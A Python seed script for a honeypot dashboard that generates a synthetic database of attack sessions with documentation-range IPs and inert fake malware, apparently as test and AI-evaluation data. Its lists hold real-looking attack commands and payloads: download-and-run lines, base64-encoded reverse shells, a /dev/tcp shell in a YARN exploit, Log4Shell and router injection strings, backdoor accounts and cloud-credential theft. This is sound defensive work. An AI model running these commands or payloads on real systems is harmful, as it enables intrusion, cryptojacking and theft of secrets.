"""Génère une base de DÉMONSTRATION réaliste (14 jours) dans ./data-demo, séparée des vraies données.

    python scripts/seed_demo.py
    HP_DATA_DIR=./data-demo HP_DASH_PASSWORD=... python -m dashboard.app

Toutes les IP proviennent des plages réservées à la documentation (RFC 5737) :
192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24. Les « malwares » sont des fichiers inertes.
"""
import hashlib
import os
import random
import shutil
import sqlite3
import sys
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from honeypot.mitre import BRUTE_FORCE, VALID_ACCOUNTS, classify_command, classify_http, ids  # noqa: E402
from honeypot.storage import SCHEMA  # noqa: E402

OUT = ROOT / "data-demo"
DAYS = 14
rng = random.Random(1337)
NOW = datetime.now(timezone.utc).replace(microsecond=0)


def ip_pool(n):
    nets = ["192.0.2.", "198.51.100.", "203.0.113."]
    pool = {f"{rng.choice(nets)}{rng.randint(1, 254)}" for _ in range(n * 3)}
    return list(pool)[:n]


def ts_random():
    """Horodatage sur 14 jours, plus dense la nuit (UTC) et pic de campagne au jour J-4."""
    while True:
        day = rng.random() ** 0.8 * DAYS
        t = NOW - timedelta(days=day)
        weight = 0.55 + 0.45 * (1 if t.hour in range(0, 7) or t.hour >= 21 else 0)
        if 3.4 < day < 4.6:
            weight += 0.9
        if rng.random() < weight / 1.9:
            return t


def iso(t):
    return t.isoformat(timespec="seconds")


USERS = ["root"] * 18 + ["admin"] * 6 + ["ubuntu", "user", "test", "oracle", "postgres", "pi", "git",
                                          "support", "guest", "ftpuser", "deploy", "hadoop", "debian", "centos"]
PASSWORDS = ["123456", "root", "admin", "password", "12345678", "1234", "toor", "123", "qwerty", "admin123",
             "P@ssw0rd", "1qaz2wsx", "raspberry", "ubuntu", "test", "changeme", "000000", "root123",
             "Huawei@123", "abc123", "111111", "default", "passw0rd", "letmein", "welcome1", "Admin@2024",
             "ZAQ!2wsx", "server", "dragon", "master"]
SSH_CLIENTS = ["SSH-2.0-Go", "SSH-2.0-libssh2_1.10.0", "SSH-2.0-libssh_0.9.6", "SSH-2.0-paramiko_3.4.0",
               "SSH-2.0-OpenSSH_8.2p1", "SSH-2.0-PUTTY", "SSH-2.0-AsyncSSH_2.14.2"]

OUTLAW_KEY = ("ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2"
              "/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr")

RECON_CHAINS = [
    "uname -a",
    "cat /proc/cpuinfo | grep name | wc -l",
    "free -m | grep Mem | awk '{print $2 ,$3, $4, $5, $6, $7}'",
    "ls -lh $(which ls)",
    "crontab -l",
    "w",
    "uname -m",
    "cat /proc/cpuinfo | grep model | grep name | wc -l",
    "top",
    "lscpu | grep Model",
    "df -h | head -n 2 | awk 'FNR == 2 {print $2;}'",
    "whoami",
    "nproc",
    "cat /etc/os-release",
    "id",
    "ifconfig",
    "ps aux",
]

OUTLAW = [
    "cd ~; chattr -ia .ssh; lockr -ia .ssh",
    f'cd ~ && rm -rf .ssh && mkdir .ssh && echo "{OUTLAW_KEY}">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~',
    "echo \"root:Xq8Lw2vRk9Tz\"|chpasswd|bash",
]

MIRAI = [
    "enable", "system", "shell", "sh",
    "/bin/busybox ECCHI",
    "cd /tmp || cd /var/run || cd /mnt || cd /root || cd /",
    "wget http://198.51.100.23/bins.sh; chmod 777 bins.sh; sh bins.sh",
    "tftp 198.51.100.23 -c get tftp1.sh; chmod 777 tftp1.sh; sh tftp1.sh",
    "/bin/busybox wget http://198.51.100.23/mips -O .m; chmod 777 .m; ./.m telnet.mips",
    "rm -rf bins.sh tftp1.sh",
    "/bin/busybox ECCHI",
]

MINER = [
    "cat /proc/cpuinfo | grep name | head -n 1",
    "nproc",
    "curl -s http://203.0.113.77/xmr.sh | bash",
    "cd /dev/shm; wget -q http://203.0.113.77/xmrig -O .x; chmod +x .x",
    "nohup ./.x -o stratum+tcp://pool.minexmr.example:4444 -u 48edfHu7V9Z84YzzMa6fUueoELZ9ZRXq9VetWzYGzKt52XU5xvqgzYnDK9URnRoJMk1j8nLwEVsaSWJ4fhdUyZijBGUicoD --donate-level 1 -B &",
    '(crontab -l 2>/dev/null; echo "*/10 * * * * curl -s http://203.0.113.77/xmr.sh | bash") | crontab -',
    "pkill -f kdevtmpfsi; pkill -f kinsing",
    "iptables -F; ufw disable",
    "history -c; unset HISTFILE; rm -rf ~/.bash_history",
]

OBFUSCATED = [
    "echo Y2QgL3RtcDsgd2dldCBodHRwOi8vMTk4LjUxLjEwMC40Mi9ib3Q7IGNobW9kICt4IGJvdDsgLi9ib3Q= | base64 -d | bash",
    "echo 'IyEvYmluL3NoCnVuYW1lIC1hOyBuY2F0IC1lIC9iaW4vc2ggMTkyLjAuMi4xNSA0NDQ0' | base64 --decode | sh",
]

LATERAL = [
    "cat ~/.ssh/known_hosts",
    "cat ~/.bash_history | grep ssh",
    "ssh -o StrictHostKeyChecking=no root@10.0.0.21",
    "nmap -sS -p 22 10.0.0.0/24",
    "cat /etc/shadow",
    "useradd -m -s /bin/bash sysbackup; echo 'sysbackup:Backup#2024' | chpasswd",
    "echo 'sysbackup ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers",
]

NOVEL_BOT = [
    "uname -s -m",
    "cd /dev/shm || cd /var/tmp",
    "curl -fsSk https://198.51.100.99/r/x86_64 -o .kworkerd",
    "chmod 755 .kworkerd",
    "./.kworkerd --daemon --cfg=eyJwb29sIjoiMTk4LjUxLjEwMC45OTo0NDMiLCJ3IjoiYm90In0=",
    "echo 'vm.nr_hugepages=1280' >> /etc/sysctl.conf",
    "systemctl mask --now apparmor rsyslog",
    "ln -sf /dev/null ~/.bash_history",
]

CLOUD_HUNT = [
    "env | grep -iE 'key|secret|token'",
    "cat ~/.aws/credentials",
    "aws sts get-caller-identity",
    "ls -la /var/run/secrets/kubernetes.io/serviceaccount",
    "cat /var/run/secrets/kubernetes.io/serviceaccount/token",
    "kubectl get secrets -A",
    "docker ps -a",
    "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "find / -name '*.pem' -o -name 'id_rsa' 2>/dev/null | head",
    "gcloud auth list",
]

NOVEL_HTTP = [
    ("POST", "/ws/v1/cluster/apps/new-application", "{}"),
    ("POST", "/ws/v1/cluster/apps", '{"application-id":"application_1","am-container-spec":{"commands":{"command":"bash -i >& /dev/tcp/192.0.2.15/4444 0>&1"}}}'),
    ("POST", "/mgmt/tm/util/bash", '{"command":"run","utilCmdArgs":"-c id"}'),
    ("POST", "/api/jsonws/invoke", "cmd=%7B%22%2Fexpandocolumn%2Fupdate-column%22%3A%7B%7D%7D&p_auth=Zx9&formDate=1700000000"),
    ("GET", "/ui/vropspluginui/rest/services/uploadova", ""),
]

HTTP_PROBES = [
    ("GET", "/.env", "", None),
    ("GET", "/.git/config", "", None),
    ("GET", "/wp-login.php", "", None),
    ("POST", "/wp-login.php", "log=admin&pwd=admin123&wp-submit=Log+In", None),
    ("POST", "/wp-login.php", "log=admin&pwd=password&wp-submit=Log+In", None),
    ("GET", "/phpmyadmin/", "", None),
    ("GET", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php echo md5(\"phpunit\"); ?>", None),
    ("GET", "/cgi-bin/luci/;stok=/locale", "form=country&operation=write&country=$(cd /tmp; rm -rf *; wget http://198.51.100.23/tenda.sh; sh tenda.sh)", None),
    ("POST", "/GponForm/diag_Form", "XWebPageName=diag&diag_action=ping&wan_conlist=0&dest_host=`busybox+wget+http://198.51.100.23/gpon+-O+/tmp/gaf;sh+/tmp/gaf`&ipv=0", None),
    ("GET", "/shell", "cd+/tmp;rm+-rf+*;wget+http://198.51.100.23/jaws;sh+/tmp/jaws", None),
    ("POST", "/boaform/admin/formLogin", "username=admin&psd=Feefifofum", None),
    ("GET", "/", "", "${jndi:ldap://192.0.2.200:1389/Exploit}"),
    ("GET", "/api/v1/users?id=1' OR '1'='1", "", None),
    ("GET", "/actuator/env", "", None),
    ("GET", "/../../../../etc/passwd", "", None),
    ("GET", "/backup.sql", "", None),
    ("GET", "/robots.txt", "", None),
    ("GET", "/favicon.ico", "", None),
    ("GET", "/", "", None),
]
UAS = ["Mozilla/5.0 zgrab/0.x", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36",
       "python-requests/2.31.0", "Go-http-client/1.1", "Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))",
       "curl/8.4.0", "Mozilla/5.0 (compatible; CensysInspect/1.1; +https://about.censys.io/)", "Hello, World", "masscan/1.3"]


def fake_elf(machine: int, tag: str) -> bytes:
    """ELF factice et inerte : en-tête valide + octets aléatoires + chaînes typiques (aucun code exécutable)."""
    header = b"\x7fELF\x01\x01\x01" + b"\x00" * 9 + b"\x02\x00" + machine.to_bytes(2, "little") + b"\x01\x00\x00\x00"
    body = bytes(rng.randrange(256) for _ in range(2048))
    strings = (f"\x00/bin/busybox\x00/proc/net/tcp\x00POST /cdn-cgi/\x00{tag}\x00"
               "TSource Engine Query\x00/dev/watchdog\x00GET /shell?cd+/tmp\x00").encode()
    return header + body + strings + bytes(rng.randrange(256) for _ in range(1024))


ARTIFACTS = {
    "bins.sh": ("http://198.51.100.23/bins.sh",
                b"#!/bin/sh\n# demo inerte\ncd /tmp || cd /var/run\n" + b"".join(
                    f"wget http://198.51.100.23/{a}; chmod +x {a}; ./{a} telnet.{a}\n".encode()
                    for a in ("x86", "mips", "mpsl", "arm", "arm7", "ppc", "sh4"))),
    "mips": ("http://198.51.100.23/mips", fake_elf(8, "ECCHI")),
    "arm7": ("http://198.51.100.23/arm7", fake_elf(40, "ECCHI")),
    "x86": ("http://198.51.100.23/x86", fake_elf(62, "ECCHI")),
    "xmr.sh": ("http://203.0.113.77/xmr.sh",
               b"#!/bin/bash\n# demo inerte\npkill -f kdevtmpfsi\ncd /dev/shm\nwget -q http://203.0.113.77/xmrig -O .x\n"
               b"chmod +x .x\nnohup ./.x -o stratum+tcp://pool.minexmr.example:4444 --donate-level 1 -B &\n"),
    "xmrig": ("http://203.0.113.77/xmrig", fake_elf(62, "xmrig 6.21.0 RandomX")),
    "tenda.sh": ("http://198.51.100.23/tenda.sh", b"#!/bin/sh\n# demo inerte\nwget http://198.51.100.23/arm7 -O /tmp/.a; chmod 777 /tmp/.a; /tmp/.a tenda\n"),
    "authorized_keys": ("/root/.ssh/authorized_keys", (OUTLAW_KEY + "\n").encode()),
    "upload.php": ("ftp:upload.php", b"<?php /* demo inerte */ if(isset($_REQUEST['c'])){ echo 'disabled'; } ?>\n"),
}


def guess_type(data: bytes) -> str:
    from honeypot.capture import guess_type as g
    return g(data)


def main(out_dir: Path | None = None):
    out = Path(out_dir) if out_dir else OUT
    if out.exists():
        shutil.rmtree(out)
    (out / "quarantine").mkdir(parents=True)
    db = sqlite3.connect(out / "honeypot.db")
    db.executescript(SCHEMA)
    open(out / "events.jsonl", "w").close()

    shas = {}
    for name, (src, data) in ARTIFACTS.items():
        sha = hashlib.sha256(data).hexdigest()
        (out / "quarantine" / sha).write_bytes(data)
        shas[name] = (sha, len(data), guess_type(data), src)

    def tech_rows(t, sid, ip, service, techs, evidence):
        for te in techs:
            db.execute("INSERT INTO techniques (ts, session_id, src_ip, service, technique_id, evidence) VALUES (?,?,?,?,?,?)",
                       (iso(t), sid, ip, service, te.id, evidence[:500]))

    def session(service, ip, start, user=None, client=None, auth=False):
        sid = uuid.uuid4().hex[:16]
        end = start + timedelta(seconds=rng.randint(3, 240))
        db.execute("INSERT INTO sessions VALUES (?,?,?,?,?,?,?,?,?)",
                   (sid, service, ip, rng.randint(32768, 60999), iso(start), iso(end), user, client, int(auth)))
        return sid

    def auth(sid, t, service, ip, user, pwd, ok, method="password"):
        db.execute("INSERT INTO auth (session_id, ts, service, src_ip, username, password, method, success) VALUES (?,?,?,?,?,?,?,?)",
                   (sid, iso(t), service, ip, user, pwd, method, int(ok)))
        tech_rows(t, sid, ip, service, [VALID_ACCOUNTS if ok else BRUTE_FORCE], f"{user}:{pwd}")

    def cmds(sid, t, service, ip, lines):
        for line in lines:
            t += timedelta(seconds=rng.uniform(0.4, 6))
            techs = classify_command(line)
            db.execute("INSERT INTO commands (session_id, ts, service, src_ip, command, techniques) VALUES (?,?,?,?,?,?)",
                       (sid, iso(t), service, ip, line, ids(techs)))
            tech_rows(t, sid, ip, service, techs, line)
        return t

    def file(sid, t, service, ip, name, method="download"):
        sha, size, ftype, src = shas[name]
        db.execute("INSERT INTO files (session_id, ts, service, src_ip, sha256, size, filetype, source, method) VALUES (?,?,?,?,?,?,?,?,?)",
                   (sid, iso(t), service, ip, sha, size, ftype, src, method))

    # 1. Brute-force SSH (dont botnet "outlaw" qui pose sa clé SSH)
    for ip in ip_pool(140):
        client = rng.choice(SSH_CLIENTS)
        for _ in range(rng.randint(1, 9)):
            start = ts_random()
            n = rng.randint(1, 6)
            ok_at = 3 if n >= 3 and rng.random() < 0.35 else None
            user = rng.choice(USERS)
            sid = session("ssh", ip, start, client=client)
            t = start
            for k in range(1, n + 1):
                t += timedelta(seconds=rng.uniform(0.3, 2.5))
                ok = ok_at == k
                pwd = rng.choice(PASSWORDS)
                auth(sid, t, "ssh", ip, user, pwd, ok)
                if ok:
                    db.execute("UPDATE sessions SET username=?, authenticated=1 WHERE id=?", (user, sid))
                    lines = rng.sample(RECON_CHAINS, rng.randint(2, 6))
                    if rng.random() < 0.45:
                        lines = OUTLAW[:2] + lines + OUTLAW[2:]
                        t2 = cmds(sid, t, "ssh", ip, lines)
                        file(sid, t2, "ssh", ip, "authorized_keys", "shell-write")
                    elif rng.random() < 0.12:
                        cmds(sid, t, "ssh", ip, lines + [rng.choice(OBFUSCATED)])
                    else:
                        cmds(sid, t, "ssh", ip, lines)
                    break
            if rng.random() < 0.15:
                auth(sid, t, "ssh", ip, user, "SHA256:" + hashlib.sha256(ip.encode()).hexdigest()[:43], False, "publickey")

    # 2. Botnet Mirai via Telnet
    for ip in ip_pool(70):
        for _ in range(rng.randint(1, 4)):
            start = ts_random()
            sid = session("telnet", ip, start)
            t = start
            creds = [("root", "xc3511"), ("root", "vizxv"), ("admin", "admin"), ("root", "default"),
                     ("support", "support"), ("root", "1234"), ("root", "anko")]
            for k in range(1, rng.randint(2, 5) + 1):
                t += timedelta(seconds=rng.uniform(0.5, 3))
                u, p = rng.choice(creds)
                ok = k >= 3
                auth(sid, t, "telnet", ip, u, p, ok)
                if ok:
                    db.execute("UPDATE sessions SET username=?, authenticated=1 WHERE id=?", (u, sid))
                    t = cmds(sid, t, "telnet", ip, MIRAI)
                    file(sid, t, "telnet", ip, "bins.sh")
                    for a in rng.sample(["mips", "arm7", "x86"], 2):
                        file(sid, t + timedelta(seconds=2), "telnet", ip, a)
                    break

    # 3. Mineurs de cryptomonnaie
    for ip in ip_pool(18):
        for _ in range(rng.randint(1, 3)):
            start = ts_random()
            sid = session("ssh", ip, start, user="root", client="SSH-2.0-Go", auth=True)
            auth(sid, start, "ssh", ip, "root", rng.choice(PASSWORDS), True)
            t = cmds(sid, start, "ssh", ip, MINER)
            file(sid, t, "ssh", ip, "xmr.sh")
            file(sid, t, "ssh", ip, "xmrig")

    # 4. Opérateurs humains (mouvement latéral)
    for ip in ip_pool(4):
        start = ts_random()
        sid = session("ssh", ip, start, user="root", client="SSH-2.0-OpenSSH_9.6", auth=True)
        auth(sid, start, "ssh", ip, "root", "Admin@2024", True)
        cmds(sid, start, "ssh", ip, ["w", "last", "cat /etc/passwd", "ls -la /root", "cat /root/.bash_history",
                                     "ls -la /var/backups"] + LATERAL)

    # 5. Scanners et exploits HTTP
    for ip in ip_pool(170):
        ua = rng.choice(UAS)
        for _ in range(rng.randint(1, 12)):
            t = ts_random()
            method, path, body, hdr = rng.choice(HTTP_PROBES)
            target = path.split("?")[0]
            query = path.split("?")[1] if "?" in path else ""
            agent = hdr or ua
            techs = classify_http(method, path, body + ("\n" + hdr if hdr else ""), agent)
            db.execute("INSERT INTO http_requests (ts, src_ip, method, path, query, user_agent, body, techniques) VALUES (?,?,?,?,?,?,?,?)",
                       (iso(t), ip, method, target, query, agent, body, ids(techs)))
            tech_rows(t, None, ip, "http", techs, f"{method} {path} {body}"[:500])
            if "pwd=" in body:
                pwd = body.split("pwd=")[1].split("&")[0]
                auth(None, t, "http", ip, "admin", pwd, False, method=f"form {target}")
            if "tenda.sh" in body:
                file(None, t, "http", ip, "tenda.sh")

    # 6. Dépôts FTP
    for ip in ip_pool(12):
        start = ts_random()
        sid = session("ftp", ip, start, user="anonymous", auth=True)
        auth(sid, start, "ftp", ip, "anonymous", "mozilla@example.com", True)
        cmds(sid, start, "ftp", ip, ["USER anonymous", "SYST", "PASV", "LIST", "PASV", "STOR upload.php", "QUIT"])
        file(sid, start + timedelta(seconds=4), "ftp", ip, "upload.php", "upload")

    # 7. ATTAQUES INÉDITES — vérité terrain pour évaluer l'IA (aucune règle ne les décrit entièrement)
    db.execute("CREATE TABLE demo_truth (kind TEXT, ref TEXT, label TEXT)")

    def recent(hours_max):
        return NOW - timedelta(hours=rng.uniform(1, hours_max))

    def human_cmds(sid, t, ip, lines):
        """Rythme humain : délais longs et irréguliers."""
        for line in lines:
            t += timedelta(seconds=rng.choice([rng.uniform(3, 9), rng.uniform(20, 95)]))
            techs = classify_command(line)
            db.execute("INSERT INTO commands (session_id, ts, service, src_ip, command, techniques) VALUES (?,?,?,?,?,?)",
                       (sid, iso(t), "ssh", ip, line, ids(techs)))
            tech_rows(t, sid, ip, "ssh", techs, line)

    # 7a. nouvelle campagne de botnet (« kworkerd »), apparue il y a moins de 48 h
    for ip in ip_pool(5):
        for _ in range(rng.randint(1, 2)):
            start = recent(46)
            sid = session("ssh", ip, start, user="root", client="SSH-2.0-Go", auth=True)
            auth(sid, start, "ssh", ip, "root", rng.choice(PASSWORDS), True)
            cmds(sid, start, "ssh", ip, NOVEL_BOT)
            db.execute("INSERT INTO demo_truth VALUES ('session', ?, 'campagne kworkerd')", (sid,))

    # 7b. opérateur humain qui chasse les secrets cloud (AWS, Kubernetes)
    for ip in ip_pool(2):
        start = recent(40)
        sid = session("ssh", ip, start, user="ubuntu", client="SSH-2.0-OpenSSH_9.7", auth=True)
        auth(sid, start, "ssh", ip, "ubuntu", "ubuntu", True)
        human_cmds(sid, start, ip, rng.sample(CLOUD_HUNT, len(CLOUD_HUNT)))
        db.execute("INSERT INTO demo_truth VALUES ('session', ?, 'chasse aux secrets cloud')", (sid,))

    # 7c. exploits web récents, absents des signatures
    for method, path, body in NOVEL_HTTP:
        for ip in ip_pool(rng.randint(1, 2)):
            t = recent(60)
            techs = classify_http(method, path, body, UAS[1])
            cur = db.execute("INSERT INTO http_requests (ts, src_ip, method, path, query, user_agent, body, techniques) VALUES (?,?,?,?,?,?,?,?)",
                             (iso(t), ip, method, path, "", UAS[1], body, ids(techs)))
            tech_rows(t, None, ip, "http", techs, f"{method} {path} {body}"[:500])
            db.execute("INSERT INTO demo_truth VALUES ('http', ?, ?)", (str(cur.lastrowid), path))

    db.commit()
    counts = {t: db.execute(f"SELECT COUNT(*) FROM {t}").fetchone()[0]
              for t in ("sessions", "auth", "commands", "files", "http_requests", "techniques", "demo_truth")}
    db.close()
    print("Base de démo créée dans", out)
    print(counts)


if __name__ == "__main__":
    main()
